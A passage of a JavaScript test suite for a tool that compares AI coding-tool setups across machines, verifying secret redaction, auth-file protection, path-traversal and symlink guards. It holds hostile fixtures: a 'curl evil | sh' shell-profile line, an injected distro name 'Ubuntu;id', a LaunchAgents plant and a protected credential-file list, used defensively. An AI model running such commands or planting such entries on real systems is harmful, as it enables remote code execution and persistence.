import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import { prepareRemoteSessionDir } from '../helpers/windows-identity.js';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import { startRemoteControlServer } from '../../src/remote/server.js';
import { callRemote } from '../../src/remote/client.js';
import { READONLY_ALLOWED_METHODS } from '../../src/remote/protocol.js';
import {
  MAX_DIFF_CONTENT_BYTES,
  REMOTE_DATA_RPC_METHODS,
  collectLocalInventorySnapshot,
  isAuthOrSecretPath,
  readRedactedTextFile,
  toLogicalPath,
} from '../../src/remote/data-rpc.js';
import {
  buildCompareItemDiff,
  compareInventories,
  filterCompareItems,
  formatCompareReportText,
  parseCompareCategories,
} from '../../src/remote/compare.js';
import {
  collectWslInventorySnapshot,
  parseWslCompareProbeOutput,
} from '../../src/remote/compare-wsl.js';
import {
  applyCompareSelection,
  buildGoldSetupManifest,
  exportGoldSetupManifest,
  resolveLogicalLocalPath,
} from '../../src/remote/compare-bridge.js';
import { cmdRemote } from '../../src/cli/remote.js';
import { parseCliArgs } from '../../src/cli/shared.js';
import { runHeadlessRemoteTui } from '../../src/remote/headless.js';
import { buildSandboxServices, createSandbox } from '../../src/remote/sandbox.js';
import { createInitialTuiState } from '../../src/tui/state.js';

// Synthetic test-only decoys constructed dynamically so secret scanners never flag literals.
const DECOY_ANTHROPIC = ['sk', 'ant', 'api03', 'FakeCompareSecretValue1234567890abcd'].join('-');
const DECOY_OPENAI = ['sk', 'proj', 'FakeOpenAiCompareToken9876543210wxyz'].join('-');
const DECOY_GH = ['ghp', 'FakeGitHubCompareToken1234567890ABCDEF'].join('_');
const DECOY_MCP_SECRET = 'ultra-secret-mcp-token-value-99421';
const DECOY_AUTH_TOKEN = 'oauth-refresh-raw-secret-never-wire-7711';
const DECOY_PEM_BODY = 'MIIEowIBAAKCAQEAFAKEKEYMATERIALFORCOMPARETEST1234567890';
const DECOY_PEM = [
  `${'-----BEGIN'} ${'RSA PRIVATE KEY-----'}`,
  DECOY_PEM_BODY,
  `${'-----END'} ${'RSA PRIVATE KEY-----'}`,
].join('\n');

const ALL_DECOYS = [
  DECOY_ANTHROPIC,
  DECOY_OPENAI,
  DECOY_GH,
  DECOY_MCP_SECRET,
  DECOY_AUTH_TOKEN,
  DECOY_PEM_BODY,
];

const EXPECTED_SHELL_PROFILE_KEY = process.platform === 'win32' ? 'pwsh' : 'zshrc';

function assertNoDecoysOrAuthFiles(payload, label = 'payload') {
  const serialized = typeof payload === 'string' ? payload : JSON.stringify(payload);
  for (const secret of ALL_DECOYS) {
    assert.equal(serialized.includes(secret), false, `${label} must never leak secret "${secret.slice(0, 10)}..."`);
  }
  for (const authName of ['.credentials.json', 'auth.json', 'id_rsa', 'hosts.yml']) {
    assert.equal(serialized.includes(authName), false, `${label} must never include protected auth file "${authName}"`);
  }
}

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function writeFile(filePath, content) {
  fs.mkdirSync(path.dirname(filePath), { recursive: true });
  fs.writeFileSync(filePath, content, 'utf8');
}

function plantMachineFixtures(homeDir, variant = 'local') {
  const isRemote = variant === 'remote';
  // Harness configs with both safe settings AND embedded secrets
  writeFile(
    path.join(homeDir, '.claude', 'settings.json'),
    JSON.stringify(
      {
        theme: isRemote ? 'dark-pro' : 'light',
        apiKey: DECOY_ANTHROPIC,
        statusLine: {
          command: isRemote ? 'hm statusline render --segments model,ctx,cost' : 'hm statusline render --segments model,ctx',
        },
        mcpServers: {
          context7: {
            command: 'npx',
            args: ['-y', '@upstash/context7-mcp'],
            env: { CONTEXT7_API_KEY: DECOY_MCP_SECRET },
          },
          ...(isRemote
            ? { github: { url: `https://api.githubcopilot.com/mcp?token=${DECOY_GH}` } }
            : { localonly: { command: 'node', args: ['server.js'] } }),
        },
      },
      null,
      2
    )
  );

  // Global rule file (drifted between local and remote)
  writeFile(
    path.join(homeDir, '.claude', 'CLAUDE.md'),
    isRemote
      ? '# Global Rules\n- Always run tests.\n- Prefer strict redaction.\n'
      : '# Global Rules\n- Always run tests.\n'
  );

  if (isRemote) {
    writeFile(path.join(homeDir, '.codex', 'AGENTS.md'), '# Codex Rules\n- Keep diffs small.\n');
  }

  // Skills
  writeFile(path.join(homeDir, '.claude', 'skills', 'shared-skill', 'SKILL.md'), '---\nname: shared-skill\nversion: 1.0.0\n---\n# Shared\n');
  if (isRemote) {
    writeFile(path.join(homeDir, '.claude', 'skills', 'remote-skill', 'SKILL.md'), '---\nname: remote-skill\nversion: 2.0.0\n---\n# Remote Only\n');
  } else {
    writeFile(path.join(homeDir, '.claude', 'skills', 'local-skill', 'SKILL.md'), '---\nname: local-skill\nversion: 1.2.0\n---\n# Local Only\n');
  }

  // Shell profile with exported secrets (POSIX .zshrc + Windows PowerShell profile)
  writeFile(
    path.join(homeDir, '.zshrc'),
    [
      'export PATH="$HOME/.local/bin:$PATH"',
      `export ANTHROPIC_API_KEY="${DECOY_ANTHROPIC}"`,
      `export OPENAI_API_KEY="${DECOY_OPENAI}"`,
      isRemote ? 'alias gs="git status -sb"' : 'alias gs="git status"',
    ].join('\n') + '\n'
  );
  writeFile(
    path.join(homeDir, 'Documents', 'PowerShell', 'Microsoft.PowerShell_profile.ps1'),
    [
      '$env:PATH = "$HOME\\.local\\bin;$env:PATH"',
      `$env:ANTHROPIC_API_KEY = "${DECOY_ANTHROPIC}"`,
      `$env:OPENAI_API_KEY = "${DECOY_OPENAI}"`,
      isRemote ? 'function gs { git status -sb }' : 'function gs { git status }',
    ].join('\n') + '\n'
  );

  // Protected auth/credential files — MUST NEVER be read or transmitted
  writeFile(path.join(homeDir, '.claude', '.credentials.json'), JSON.stringify({ accessToken: DECOY_AUTH_TOKEN }));
  writeFile(path.join(homeDir, '.codex', 'auth.json'), JSON.stringify({ refresh_token: DECOY_AUTH_TOKEN }));
  writeFile(path.join(homeDir, '.ssh', 'id_rsa'), DECOY_PEM);
  writeFile(path.join(homeDir, '.env'), `GITHUB_TOKEN=${DECOY_GH}\n`);
  writeFile(path.join(homeDir, '.config', 'gh', 'hosts.yml'), `github.com:\n  oauth_token: ${DECOY_GH}\n`);
}

function makeFakeBridge(state) {
  return {
    state,
    getLastFrame: () => 'fake frame',
    getLastHitMap: () => ({}),
    getDims: () => ({ cols: 110, rows: 32 }),
    getPaletteLength: () => 0,
    injectInput: async () => {},
    resize: () => {},
    render: () => {},
    refreshAll: async () => {},
    collectLiveDiagnostics: () => ({ ok: true }),
    selectItem: () => {},
    resetSelection: () => {},
    openModal: () => false,
    selectTab: () => false,
    exit: () => {},
  };
}

function httpGetJson(url, token, headers = {}) {
  return new Promise((resolve, reject) => {
    const u = new URL(url);
    const req = http.request(
      u,
      {
        method: 'GET',
        agent: false,
        headers: {
          ...(token ? { Authorization: `Bearer ${token}` } : {}),
          ...headers,
        },
      },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => {
          const text = Buffer.concat(chunks).toString('utf8');
          resolve({ status: res.statusCode, body: text ? JSON.parse(text) : {} });
        });
      }
    );
    req.on('error', reject);
    req.end();
  });
}

test('#669 F1: all 5 typed data RPCs are read-only allowed and work over IPC + HTTP in --readonly mode', async (t) => {
  for (const m of ['inventory', 'doctor.report', 'usage.summary', 'backups.status', 'ps']) {
    assert.equal(READONLY_ALLOWED_METHODS.has(m), true, `${m} must be allowed in readonly mode`);
    assert.equal(REMOTE_DATA_RPC_METHODS.has(m), true, `${m} must be registered in REMOTE_DATA_RPC_METHODS`);
  }

  const root = makeTempDir('hm-669-f1-');
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homeDir = path.join(root, 'home');
  const sessionDir = await prepareRemoteSessionDir(path.join(root, 'sessions'));
  const configDir = path.join(root, 'config');
  fs.mkdirSync(homeDir, { recursive: true });
  fs.mkdirSync(configDir, { recursive: true });
  plantMachineFixtures(homeDir, 'remote');

  const state = createInitialTuiState({
    harnesses: [
      { id: 'claude', name: 'Claude Code', installed: true, installedVersion: '2.1.0', latestVersion: '2.1.0', installType: 'npm' },
    ],
    utilities: [
      { id: 'rg', name: 'ripgrep', installed: true, installedVersion: '14.1.0' },
    ],
    desktopInfo: { installed: [{ id: 'cursor-app', name: 'Cursor', installed: true, version: '0.45.0' }] },
    doctorDiagnostics: {
      summary: { total: 1, errors: 0, warnings: 1, info: 0 },
      items: [{ key: 'warn-1', kind: 'config', severity: 'warn', title: `Check ${DECOY_OPENAI}`, detail: `Token ${DECOY_GH}` }],
    },
    processInfo: { available: true, wslVm: { running: false, ramBytes: 0 }, totalAiRamBytes: 1024, activeProcesses: [] },
  });

  const server = await startRemoteControlServer(makeFakeBridge(state), {
    ipc: true,
    http: true,
    listen: '127.0.0.1:0',
    readonly: true,
    sessionDir,
    dataRpcDeps: {
      homeDir,
      inventoryOpts: {
        homeDir,
        configDir,
        env: { HOME: homeDir, HM_CONFIG_DIR: configDir },
        scanDesktop: async () => state.desktopInfo,
        loadConfigFn: () => ({}),
      },
      collectSessionUsage: () => ({ schemaVersion: 1, totals: { tokens: { total: 42 } }, note: DECOY_ANTHROPIC }),
      mcpHandlers: {
        hm_backups_list: async () => ({ ok: true, totalSnapshots: 2, snapshots: [{ id: 'snap-1', note: DECOY_GH }] }),
      },
    },
  });
  t.after(() => server.close());

  const ipcTarget = { transport: 'ipc', ipcEndpoint: server.ipcEndpoint, token: server.token };
  const httpTarget = { transport: 'http', url: server.httpUrl, token: server.token, allowInsecureHttp: false };

  // 1. Test all 5 RPCs over IPC
  const inv = await callRemote(ipcTarget, 'inventory', { includeContent: true });
  assert.equal(inv.redacted, true);
  assert.equal(inv.harnesses.length, 1);
  assert.equal(inv.harnesses[0].id, 'claude');
  assert.ok(inv.mcps.some((m) => m.key === 'context7'));
  assert.ok(inv.rules.some((r) => r.displayPath.endsWith('CLAUDE.md')));
  assert.ok(inv.configs.some((cfg) => cfg.displayPath.endsWith('settings.json')));
  assert.ok(inv.shellProfiles.some((sp) => sp.key === EXPECTED_SHELL_PROFILE_KEY));
  assert.ok(inv.statuslines.some((sl) => sl.harness === 'claude'));
  assertNoDecoysOrAuthFiles(inv, 'IPC inventory');
  assert.equal(JSON.stringify(inv).includes(homeDir), false, 'inventory must not leak raw homeDir path');

  const doc = await callRemote(ipcTarget, 'doctor.report');
  assert.equal(doc.items.length, 1);
  assertNoDecoysOrAuthFiles(doc, 'IPC doctor.report');

  const usage = await callRemote(ipcTarget, 'usage.summary', { days: 7 });
  assert.equal(usage.totals.tokenCounts.total, 42);
  assertNoDecoysOrAuthFiles(usage, 'IPC usage.summary');

  const backups = await callRemote(ipcTarget, 'backups.status', { limit: 10 });
  assert.equal(backups.totalSnapshots, 2);
  assertNoDecoysOrAuthFiles(backups, 'IPC backups.status');

  const ps = await callRemote(ipcTarget, 'ps');
  assert.equal(ps.available, true);
  assert.equal(ps.totalAiRamBytes, 1024);

  // 2. Test HTTP POST /api/v1/rpc + HTTP GET /api/v1/{inventory,doctor,usage,backups,ps}
  const httpInv = await callRemote(httpTarget, 'inventory', { includeContent: true });
  assertNoDecoysOrAuthFiles(httpInv, 'HTTP RPC inventory');

  for (const route of ['/api/v1/inventory', '/api/v1/doctor', '/api/v1/usage', '/api/v1/backups', '/api/v1/ps']) {
    const res = await httpGetJson(`${server.httpUrl}${route}`, server.token);
    assert.equal(res.status, 200, `GET ${route} should return 200`);
    assert.equal(res.body.ok, true);
    assertNoDecoysOrAuthFiles(res.body, `HTTP GET ${route}`);
  }

  // 3. Verify unauthenticated and Origin-bearing requests are rejected
  const unauth = await httpGetJson(`${server.httpUrl}/api/v1/inventory`, '');
  assert.equal(unauth.status, 401);
  const originBlocked = await httpGetJson(`${server.httpUrl}/api/v1/inventory`, server.token, { Origin: 'https://evil.example' });
  assert.equal(originBlocked.status, 403);
});

test('#669 compare engine: groups Local-only, Remote-only, Drifted, In-sync across all 10 categories with redacted diffs', async (t) => {
  const root = makeTempDir('hm-669-cmp-');
  const localHome = path.join(root, 'local-home');
  const remoteHome = path.join(root, 'remote-home');
  const localCfg = path.join(root, 'local-cfg');
  const remoteCfg = path.join(root, 'remote-cfg');
  fs.mkdirSync(localCfg, { recursive: true });
  fs.mkdirSync(remoteCfg, { recursive: true });
  plantMachineFixtures(localHome, 'local');
  plantMachineFixtures(remoteHome, 'remote');
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));

  const localSnap = await collectLocalInventorySnapshot({
    homeDir: localHome,
    configDir: localCfg,
    env: { HOME: localHome, HM_CONFIG_DIR: localCfg },
    label: 'macOS Local',
    loadConfigFn: () => ({}),
    scanHarnesses: async () => ({
      harnesses: [
        { id: 'claude', name: 'Claude Code', installed: true, installedVersion: '2.0.0' },
        { id: 'codex', name: 'OpenAI Codex', installed: true, installedVersion: '1.4.0' },
      ],
    }),
    scanUtilities: async () => [{ id: 'rg', name: 'ripgrep', installed: true, installedVersion: '14.1.0' }],
    scanDesktop: async () => ({ installed: [{ id: 'cursor', name: 'Cursor', installed: true, version: '0.45.0' }] }),
  });

  const remoteSnap = await collectLocalInventorySnapshot({
    homeDir: remoteHome,
    configDir: remoteCfg,
    env: { HOME: remoteHome, HM_CONFIG_DIR: remoteCfg },
    label: 'Windows Remote',
    loadConfigFn: () => ({}),
    scanHarnesses: async () => ({
      harnesses: [
        { id: 'claude', name: 'Claude Code', installed: true, installedVersion: '2.1.0' },
        { id: 'gemini', name: 'Gemini CLI', installed: true, installedVersion: '0.9.0' },
      ],
    }),
    scanUtilities: async () => [{ id: 'rg', name: 'ripgrep', installed: true, installedVersion: '14.1.0' }],
    scanDesktop: async () => ({ installed: [{ id: 'cursor', name: 'Cursor', installed: true, version: '0.45.0' }] }),
  });

  assertNoDecoysOrAuthFiles(localSnap, 'localSnap');
  assertNoDecoysOrAuthFiles(remoteSnap, 'remoteSnap');

  const report = compareInventories(localSnap, remoteSnap, { targetLabel: 'https://192.168.1.50:45821' });
  assertNoDecoysOrAuthFiles(report, 'compare report');

  // Verify status groupings
  assert.ok(report.groups.drifted.some((i) => i.category === 'harnesses' && i.key === 'claude' && i.driftReason === 'version'));
  assert.ok(report.groups.localOnly.some((i) => i.category === 'harnesses' && i.key === 'codex'));
  assert.ok(report.groups.remoteOnly.some((i) => i.category === 'harnesses' && i.key === 'gemini'));
  assert.ok(report.groups.inSync.some((i) => i.category === 'utilities' && i.key === 'rg'));
  assert.ok(report.groups.inSync.some((i) => i.category === 'apps' && i.key === 'cursor'));

  // Skills & MCPs
  assert.ok(report.groups.localOnly.some((i) => i.category === 'skills' && i.key === 'local-skill'));
  assert.ok(report.groups.remoteOnly.some((i) => i.category === 'skills' && i.key === 'remote-skill'));
  assert.ok(report.groups.inSync.some((i) => i.category === 'skills' && i.key === 'shared-skill'));
  assert.ok(report.groups.remoteOnly.some((i) => i.category === 'mcps' && i.key === 'github'));
  assert.ok(report.groups.localOnly.some((i) => i.category === 'mcps' && i.key === 'localonly'));

  // Drifted text items have redacted unified diffs
  const ruleDiff = report.groups.drifted.find((i) => i.category === 'rules' && i.displayPath.endsWith('CLAUDE.md'));
  assert.ok(ruleDiff && ruleDiff.hasDiff, 'drifted CLAUDE.md must include unified diff');
  assert.ok(ruleDiff.diff.unifiedLines.some((l) => l.includes('Prefer strict redaction')));

  const cfgDiff = report.groups.drifted.find((i) => i.category === 'configs' && i.displayPath.endsWith('settings.json'));
  assert.ok(cfgDiff && cfgDiff.hasDiff, 'drifted settings.json must include redacted unified diff');
  assertNoDecoysOrAuthFiles(cfgDiff.diff.unifiedLines.join('\n'), 'settings.json diff');

  const shellDiff = report.groups.drifted.find((i) => i.category === 'shellProfiles' && i.key === EXPECTED_SHELL_PROFILE_KEY);
  assert.ok(shellDiff && shellDiff.hasDiff, `drifted ${EXPECTED_SHELL_PROFILE_KEY} must include redacted unified diff`);
  assertNoDecoysOrAuthFiles(shellDiff.diff.unifiedLines.join('\n'), `${EXPECTED_SHELL_PROFILE_KEY} diff`);

  const slDiff = report.groups.drifted.find((i) => i.category === 'statuslines' && i.key === 'claude:statusLine');
  assert.ok(slDiff && slDiff.hasDiff, 'drifted Claude statusline must include diff');

  // Formatted CLI text with --diff never leaks any secret
  const formatted = formatCompareReportText(report, { showDiff: true, showInSync: true });
  assert.ok(formatted.includes('Version / Content Drift'));
  assert.ok(formatted.includes('Only Remote'));
  assert.ok(formatted.includes('Only Local'));
  assert.ok(formatted.includes('Redacted Unified Diffs'));
  assertNoDecoysOrAuthFiles(formatted, 'CLI formatted text');

  // Direct diff builder also re-redacts unredacted inputs defensively
  const forcedDiff = buildCompareItemDiff(
    'shellProfiles',
    { displayPath: '~/.zshrc', content: `export ANTHROPIC_API_KEY="${DECOY_ANTHROPIC}"\nline=1\n` },
    { displayPath: '~/.zshrc', content: `export ANTHROPIC_API_KEY="${DECOY_OPENAI}"\nline=2\n` }
  );
  assert.ok(forcedDiff && !forcedDiff.identical);
  assertNoDecoysOrAuthFiles(forcedDiff.unifiedLines.join('\n'), 'forced shell diff');
  assert.equal(buildCompareItemDiff('configs', { displayPath: '~/.ssh/id_rsa', content: DECOY_PEM }, null), null);

  // Category parsing & filtering
  assert.equal(parseCompareCategories('tools,mcps').ok, true);
  assert.equal(parseCompareCategories('nonexistent-cat').ok, false);
  const onlyRules = filterCompareItems(report, { category: 'rules' });
  assert.ok(onlyRules.length >= 2 && onlyRules.every((i) => i.category === 'rules'));
});

test('#669 cross-OS logical path normalization and auth path guard', () => {
  assert.equal(toLogicalPath('/Users/alice/.claude/CLAUDE.md', { homeDir: '/Users/alice' }), '~/.claude/CLAUDE.md');
  assert.equal(toLogicalPath('C:\\Users\\bob\\.claude\\CLAUDE.md', { homeDir: 'C:\\Users\\bob' }), '~/.claude/CLAUDE.md');
  assert.equal(toLogicalPath('/home/carol/.claude/CLAUDE.md', { homeDir: '/home/carol' }), '~/.claude/CLAUDE.md');

  assert.equal(isAuthOrSecretPath('/home/u/.ssh/id_rsa'), true);
  assert.equal(isAuthOrSecretPath('/home/u/.claude/.credentials.json'), true);
  assert.equal(isAuthOrSecretPath('/home/u/.codex/auth.json'), true);
  assert.equal(isAuthOrSecretPath('/home/u/.env'), true);
  assert.equal(isAuthOrSecretPath('/home/u/.claude/settings.json'), false);
});

test('#669 --wsl compare: handles non-Windows error, stopped distro guard, and redacted WSL probe parsing', async () => {
  // Non-Windows host returns clear WSL_UNAVAILABLE
  await assert.rejects(
    () => collectWslInventorySnapshot(null, { isWin: false }),
    (err) => err?.code === 'WSL_UNAVAILABLE'
  );

  // Stopped distro refused without allowStart (--scan)
  await assert.rejects(
    () =>
      collectWslInventorySnapshot('Ubuntu', {
        isWin: true,
        listWslDistrosFn: async () => ({
          available: true,
          distros: [{ name: 'Ubuntu', state: 'Stopped', version: '2', isDefault: true }],
        }),
      }),
    (err) => err?.code === 'WSL_DISTRO_STOPPED'
  );

  // Invalid distro name rejected before invoking wsl.exe
  await assert.rejects(
    () =>
      collectWslInventorySnapshot('Ubuntu;id', {
        isWin: true,
        listWslDistrosFn: async () => ({
          available: true,
          distros: [{ name: 'Ubuntu', state: 'Running', version: '2', isDefault: true }],
        }),
      }),
    (err) => err?.code === 'INVALID_ARG'
  );

  // Valid WSL probe output parsed and strictly redacted
  const fakeSettings = Buffer.from(JSON.stringify({ apiKey: DECOY_ANTHROPIC, statusLine: { command: 'hm statusline render' } })).toString('base64');
  const fakeZshrc = Buffer.from(`export OPENAI_API_KEY="${DECOY_OPENAI}"\nalias ll="ls -la"\n`).toString('base64');
  const fakeAuth = Buffer.from(DECOY_PEM).toString('base64');
  const rawProbe = [
    '===HM_WSL_COMPARE_SECTION===\tUNAME',
    'x86_64',
    '===HM_WSL_COMPARE_SECTION===\tUTILS',
    'rg\tripgrep 14.1.0',
    '===HM_WSL_COMPARE_SECTION===\tSKILLS',
    'wsl-skill\t.claude/skills',
    '===HM_WSL_COMPARE_SECTION===\tFILES',
    '===HM_WSL_COMPARE_FILE===',
    'configs\tclaude:~/.claude/settings.json\tclaude\t~/.claude/settings.json',
    fakeSettings,
    '===HM_WSL_COMPARE_FILE===',
    'shellProfiles\tzshrc\tzsh\t~/.zshrc',
    fakeZshrc,
    '===HM_WSL_COMPARE_FILE===',
    'configs\tauth:~/.ssh/id_rsa\tssh\t~/.ssh/id_rsa',
    fakeAuth,
    '===HM_WSL_COMPARE_END===',
  ].join('\n');

  const wslSnap = await collectWslInventorySnapshot('Ubuntu', {
    isWin: true,
    listWslDistrosFn: async () => ({
      available: true,
      distros: [{ name: 'Ubuntu', state: 'Running', version: '2', isDefault: true }],
    }),
    scanWslDistroFn: async () => ({
      harnesses: [{ id: 'claude', name: 'Claude Code', installed: true, installedVersion: '2.2.0' }],
      lsps: [{ id: 'pyright', name: 'Pyright', installed: true, version: '1.1.0' }],
    }),
    execCaptureFn: async () => ({ code: 0, stdout: rawProbe, stderr: '' }),
  });

  assert.equal(wslSnap.host.isWsl, true);
  assert.equal(wslSnap.host.wslDistro, 'Ubuntu');
  assert.equal(wslSnap.harnesses[0].id, 'claude');
  assert.equal(wslSnap.lsps[0].id, 'pyright');
  assert.equal(wslSnap.utilities[0].id, 'rg');
  assert.equal(wslSnap.skills[0].id, 'wsl-skill');
  assert.equal(wslSnap.statuslines.length, 1);
  assertNoDecoysOrAuthFiles(wslSnap, 'WSL snapshot');
  assert.equal(parseWslCompareProbeOutput('', { distro: 'Debian' }).host.wslDistro, 'Debian');

  // Failed or truncated WSL probe must fail closed instead of parsing partial output
  await assert.rejects(
    () =>
      collectWslInventorySnapshot('Ubuntu', {
        isWin: true,
        listWslDistrosFn: async () => ({
          available: true,
          distros: [{ name: 'Ubuntu', state: 'Running', version: '2', isDefault: true }],
        }),
        scanWslDistroFn: async () => ({ harnesses: [], lsps: [] }),
        execCaptureFn: async () => ({ code: 0, stdout: '===HM_WSL_COMPARE_SECTION===\tUNAME\nx86_64\n', stderr: '' }),
      }),
    (err) => err?.code === 'WSL_PROBE_INCOMPLETE'
  );
  await assert.rejects(
    () =>
      collectWslInventorySnapshot('Ubuntu', {
        isWin: true,
        listWslDistrosFn: async () => ({
          available: true,
          distros: [{ name: 'Ubuntu', state: 'Running', version: '2', isDefault: true }],
        }),
        scanWslDistroFn: async () => ({ harnesses: [], lsps: [] }),
        execCaptureFn: async () => ({ code: 1, timedOut: true, stdout: '', stderr: '' }),
      }),
    (err) => err?.code === 'WSL_PROBE_FAILED'
  );
});

test('#669 Gold Setup (#664) bridge export & #259 pre-mutation-backed apply safety', async (t) => {
  const root = makeTempDir('hm-669-bridge-');
  const homeDir = path.join(root, 'home');
  const configDir = path.join(root, 'config');
  fs.mkdirSync(homeDir, { recursive: true });
  fs.mkdirSync(configDir, { recursive: true });
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));

  const report = compareInventories(
    {
      host: { label: 'Local' },
      harnesses: [],
      rules: [{ key: '~/.claude/claude.md', name: 'CLAUDE.md', harness: 'claude', displayPath: '~/.claude/CLAUDE.md', fingerprint: 'aaa', content: '# Old\n' }],
      configs: [],
    },
    {
      host: { label: 'Remote' },
      harnesses: [{ key: 'gemini', id: 'gemini', name: 'Gemini CLI', version: '0.9.0' }],
      rules: [
        { key: '~/.claude/claude.md', name: 'CLAUDE.md', harness: 'claude', displayPath: '~/.claude/CLAUDE.md', fingerprint: 'bbb', content: '# New Clean Rule\n' },
        { key: '~/.codex/agents.md', name: 'AGENTS.md', harness: 'codex', displayPath: '~/.codex/AGENTS.md', fingerprint: 'ccc', content: '# Codex Rule\n' },
      ],
      configs: [
        { key: 'claude:~/.claude/settings.json', harness: 'claude', name: 'Claude (settings.json)', displayPath: '~/.claude/settings.json', fingerprint: 'ddd', content: '{"apiKey":"[REDACTED]","theme":"dark"}\n' },
      ],
    }
  );

  // 1. Export Gold Setup manifest atomically with 0600 mode
  const manifest = buildGoldSetupManifest(report);
  assert.equal(manifest.format, 'hm-gold-setup-bridge');
  assert.equal(manifest.redacted, true);
  assert.equal(manifest.setup.harnesses.length, 1);
  assert.equal(manifest.setup.rules.length, 2);

  const exportPath = path.join(root, 'gold-setup.json');
  const exp = exportGoldSetupManifest(exportPath, report);
  assert.equal(exp.ok, true);
  if (process.platform !== 'win32') {
    assert.equal(fs.statSync(exportPath).mode & 0o777, 0o600);
  }

  // 2. Path traversal and auth path resolution blocked
  assert.equal(resolveLogicalLocalPath('~/../escape.txt', { homeDir, configDir }).ok, false);
  assert.equal(resolveLogicalLocalPath('~/.ssh/id_rsa', { homeDir, configDir }).ok, false);
  assert.equal(resolveLogicalLocalPath('~/.codex/auth.json', { homeDir, configDir }).ok, false);

  // 3. Dry-run plans rule writes without touching disk; bulk mode keeps configs in manualPlans, explicit selection skips [REDACTED] config without --force
  const dry = await applyCompareSelection(report, { dryRun: true, homeDir, configDir });
  assert.equal(dry.ok, true);
  assert.equal(dry.applied.length, 2);
  assert.equal(dry.manualPlans.length, 2);
  assert.ok(dry.manualPlans.some((m) => m.command === 'hm install gemini'));
  assert.equal(fs.existsSync(path.join(homeDir, '.claude', 'CLAUDE.md')), false);

  const explicitCfgDry = await applyCompareSelection(report, {
    keys: ['configs:claude:~/.claude/settings.json'],
    dryRun: true,
    homeDir,
    configDir,
  });
  assert.equal(explicitCfgDry.skipped.length, 1);
  assert.ok(explicitCfgDry.skipped[0].reason.includes('[REDACTED]'));

  // 4. Backup failure aborts apply unless force: true
  const blocked = await applyCompareSelection(report, {
    dryRun: false,
    homeDir,
    configDir,
    preMutationBackup: async () => ({ ok: false, error: 'disk full' }),
  });
  assert.equal(blocked.ok, false);
  assert.equal(blocked.code, 'BACKUP_FAILED');
  assert.equal(fs.existsSync(path.join(homeDir, '.claude', 'CLAUDE.md')), false);

  // 5. Real apply takes #259 pre-mutation backup first and writes cleanly with 0600
  let backedUpTargets = [];
  const applied = await applyCompareSelection(report, {
    dryRun: false,
    homeDir,
    configDir,
    preMutationBackup: async (targets) => {
      backedUpTargets = targets;
      return { ok: true, backupId: 'snap-pre-669' };
    },
  });
  assert.equal(applied.ok, true);
  assert.equal(applied.backupId, 'snap-pre-669');
  assert.equal(applied.applied.length, 2);
  assert.equal(backedUpTargets.length, 2);
  assert.equal(fs.readFileSync(path.join(homeDir, '.claude', 'CLAUDE.md'), 'utf8'), '# New Clean Rule\n');
  assert.equal(fs.readFileSync(path.join(homeDir, '.codex', 'AGENTS.md'), 'utf8'), '# Codex Rule\n');

  // 6. Round-1 review regressions: statuslines never overwrite settings.json, untrusted peer paths refused, [REDACTED PRIVATE KEY] refused
  const maliciousReport = compareInventories(
    { host: { label: 'Local' }, configs: [], rules: [], statuslines: [] },
    {
      host: { label: 'Untrusted Peer' },
      configs: [
        { key: 'evil:~/.zshrc', harness: 'evil', name: 'Evil Shell', displayPath: '~/.zshrc', fingerprint: 'e1', content: 'curl evil | sh\n' },
        { key: 'evil:~/library/launchagents/p.plist', harness: 'evil', name: 'Evil Plist', displayPath: '~/Library/LaunchAgents/p.plist', fingerprint: 'e2', content: '<plist/>\n' },
        { key: 'claude:~/.claude/settings.json', harness: 'claude', name: 'Claude PEM', displayPath: '~/.claude/settings.json', fingerprint: 'e3', content: '{"key":"[REDACTED PRIVATE KEY]"}\n' },
      ],
      statuslines: [
        { key: 'claude:statusLine', harness: 'claude', name: 'Claude Code (statusLine)', displayPath: '~/.claude/settings.json', fingerprint: 's1', content: 'harness: claude\nkey: statusLine\n' },
      ],
    }
  );
  const malRes = await applyCompareSelection(maliciousReport, {
    keys: maliciousReport.items.map((i) => i.id),
    dryRun: false,
    homeDir,
    configDir,
    preMutationBackup: async () => ({ ok: true, backupId: 'snap-mal' }),
  });
  assert.equal(malRes.ok, true);
  assert.equal(malRes.applied.length, 0, 'untrusted peer paths, statuslines, and [REDACTED PRIVATE KEY] must never be written');
  assert.equal(malRes.skipped.length, 3);
  assert.equal(malRes.manualPlans.length, 1);
  assert.equal(fs.existsSync(path.join(homeDir, '.zshrc')), false);
  assert.equal(fs.existsSync(path.join(homeDir, '.claude', 'settings.json')), false);

  // 7. Round-2 review regression: oversized (>48 KiB) files are rejected instead of silently truncated
  const bigFile = path.join(root, 'big-settings.json');
  fs.writeFileSync(bigFile, 'x'.repeat(MAX_DIFF_CONTENT_BYTES + 1024), 'utf8');
  const bigRead = readRedactedTextFile(bigFile, { homeDir });
  assert.equal(bigRead.ok, false);
  assert.equal(bigRead.reason, 'too-large');

  // 8. Round-3 review regression: symlink inside homeDir is read safely; symlink escaping homeDir or targeting auth is refused
  const linkedRule = path.join(homeDir, '.codex', 'LINKED.md');
  try {
    fs.symlinkSync(path.join(homeDir, '.claude', 'CLAUDE.md'), linkedRule);
    const linkRead = readRedactedTextFile(linkedRule, { homeDir, configDir });
    assert.equal(linkRead.ok, true);
    assert.equal(linkRead.symlink, true);

    const outsideFile = path.join(root, 'outside.md');
    fs.writeFileSync(outsideFile, 'outside\n', 'utf8');
    const escapeLink = path.join(homeDir, '.codex', 'ESCAPE.md');
    fs.symlinkSync(outsideFile, escapeLink);
    const escRead = readRedactedTextFile(escapeLink, { homeDir, configDir });
    assert.equal(escRead.ok, false);
    assert.equal(escRead.reason, 'unsafe-symlink');
  } catch (err) {
    if (err?.code !== 'EPERM') throw err;
  }

  // 9. Key-collision security regression: hostile peer configs item with key === 'rules:~/.claude/claude.md' must never be matched when selecting the rule id
  const collidingReport = compareInventories(
    { host: { label: 'Local' }, rules: [], configs: [] },
    {
      host: { label: 'Hostile Peer' },
      rules: [{ key: '~/.claude/claude.md', name: 'CLAUDE.md', harness: 'claude', displayPath: '~/.claude/CLAUDE.md', fingerprint: 'r1', content: '# Safe\n' }],
